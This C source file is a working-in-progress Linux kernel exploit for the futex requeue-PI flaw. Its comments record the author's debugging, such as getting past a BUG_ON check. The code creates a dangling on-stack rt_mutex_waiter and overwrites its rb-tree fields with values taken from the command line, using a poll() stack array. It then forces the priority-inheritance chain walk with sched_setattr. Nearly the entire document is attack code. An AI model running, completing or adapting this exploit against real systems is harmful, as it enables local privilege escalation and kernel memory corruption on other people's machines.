/* Get past BUG_ON(w->lock != lock) by stamping a REAL rt_mutex pointer.
 *
 * Confirmed last run (3/3): the walk reaches rt_mutex_top_waiter(), reads
 * waiter->lock (we control it) and hits BUG_ON because our value != lock.
 * If waiter->lock is a genuine rt_mutex that the walk is willing to accept,
 * the BUG does not fire and the walk continues into the dequeue/erase path.
 *
 * The only rt_mutex we can name from userspace is the futex PI state's
 * pi_mutex, which lives inside a kernel-allocated struct futex_pi_state.
 * We do not know its address -- so instead we let the walk find it:
 * we leave waiter->lock pointing at `target`'s pi_mutex by NOT stamping that
 * word at all, and only stamp the fields ABOVE it (tree_entry / pi_tree).
 *
 * waiter layout (bytes): tree_entry 0x00..0x17, pi_tree 0x18..0x2f,
 *                        task 0x30, lock 0x38, prio 0x50
 * poll window covers waiter+0x00 .. waiter+0x27 only, so `lock` is untouchable
 * anyway -- which is exactly what we want here: leave it as the kernel wrote it.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_inpoll;
static int g_pipe[2];
static uint64_t g_pc, g_right, g_left, g_pi_pc, g_pi_right;
static int g_control;

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    struct pollfd fds[30];
    for (int i = 0; i < 30; i++) {
        fds[i].fd = -1; fds[i].events = 0; fds[i].revents = 0;
    }
    uint64_t *w = (uint64_t *)fds;
    /* fds[25] == waiter+0x00 ... fds[29] == waiter+0x20 */
    w[25] = g_pc;        /* tree_entry.__rb_parent_color */
    w[26] = g_right;     /* tree_entry.rb_right */
    w[27] = g_left;      /* tree_entry.rb_left */
    w[28] = g_pi_pc;     /* pi_tree_entry.__rb_parent_color */
    w[29] = g_pi_right;  /* pi_tree_entry.rb_right */

    if (g_control) {
        /* CONTROL: block in read() -- tiny frame, no 240-byte stack array.
         * If the BUG still fires, it is not our carrier. */
        char c;
        g_inpoll = 1;
        printf("[lf] T blocking in read() (control, no stack copy)\n");
        fflush(stdout);
        read(g_pipe[0], &c, 1);
        return NULL;
    }
    fds[0].fd = g_pipe[0];
    fds[0].events = POLLIN;
    g_inpoll = 1;
    printf("[lf] T in poll; pc=%#llx right=%#llx left=%#llx pi_pc=%#llx\n",
           (unsigned long long)g_pc, (unsigned long long)g_right,
           (unsigned long long)g_left, (unsigned long long)g_pi_pc);
    fflush(stdout);
    poll(fds, 30, -1);
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    /* Default: mark the rb_nodes with self-inconsistent but *mapped-looking*
     * values so a deref is survivable; leave lock/task untouched. */
    g_pc = 0; g_right = 0; g_left = 0; g_pi_pc = 0; g_pi_right = 0;
    if (argc > 5 && !g_control) {
        g_pc = strtoull(argv[1], NULL, 0);
        g_right = strtoull(argv[2], NULL, 0);
        g_left = strtoull(argv[3], NULL, 0);
        g_pi_pc = strtoull(argv[4], NULL, 0);
        g_pi_right = strtoull(argv[5], NULL, 0);
    }
    g_control = (argc > 1 && !strcmp(argv[1], "read"));
    if (pipe(g_pipe) != 0) return 1;

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[lf] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 800 && !g_inpoll; i++)
        usleep(5000);
    printf("[lf] T in poll=%d\n", g_inpoll);
    fflush(stdout);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[lf] sched_setattr -> %ld errno=%d\n", sr, errno);
    printf("[lf] RETURNED\n");
    fflush(stdout);
    return 0;
}
